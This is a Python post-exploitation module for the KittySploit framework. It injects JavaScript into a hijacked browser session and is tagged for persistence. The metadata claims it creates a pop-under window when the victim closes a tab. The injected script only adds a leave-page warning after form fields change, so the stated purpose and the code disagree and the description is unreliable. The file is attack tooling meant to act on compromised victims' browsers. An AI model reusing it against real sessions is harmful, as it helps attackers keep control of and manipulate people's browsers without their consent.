from kittysploit import *
from lib.post.browser.session import BrowserSessionMixin

class Module(Post, BrowserSessionMixin):

    __info__ = {
        "name": "Pop-Under Tab Closing",
        "description": "Create a pop-under window on user's tab closing",
        "author": "KittySploit Team",
        "browser": Browser.ALL,
        "platform": Platform.ALL,
        "tags": ["browser", "persistence", "post"],
        "session_type": SessionType.BROWSER,
    }   
    def check(self):
        return self.browser_check()

    

    def run(self):
        js_code = """
let preventExit = false;

// Exemple : champ de formulaire qui déclenche l'avertissement
document.querySelectorAll("input, textarea, select").forEach((element) => {
    element.addEventListener("change", () => {
        preventExit = true;
    });
});

// Suppress warning after save
function saveData() {
    preventExit = false;
}

// Le vrai beforeunload conforme aux navigateurs modernes
window.addEventListener("beforeunload", (event) => {
    if (!preventExit) return;
    event.preventDefault();
    event.returnValue = "";
});
"""
        return self.send_js(js_code)
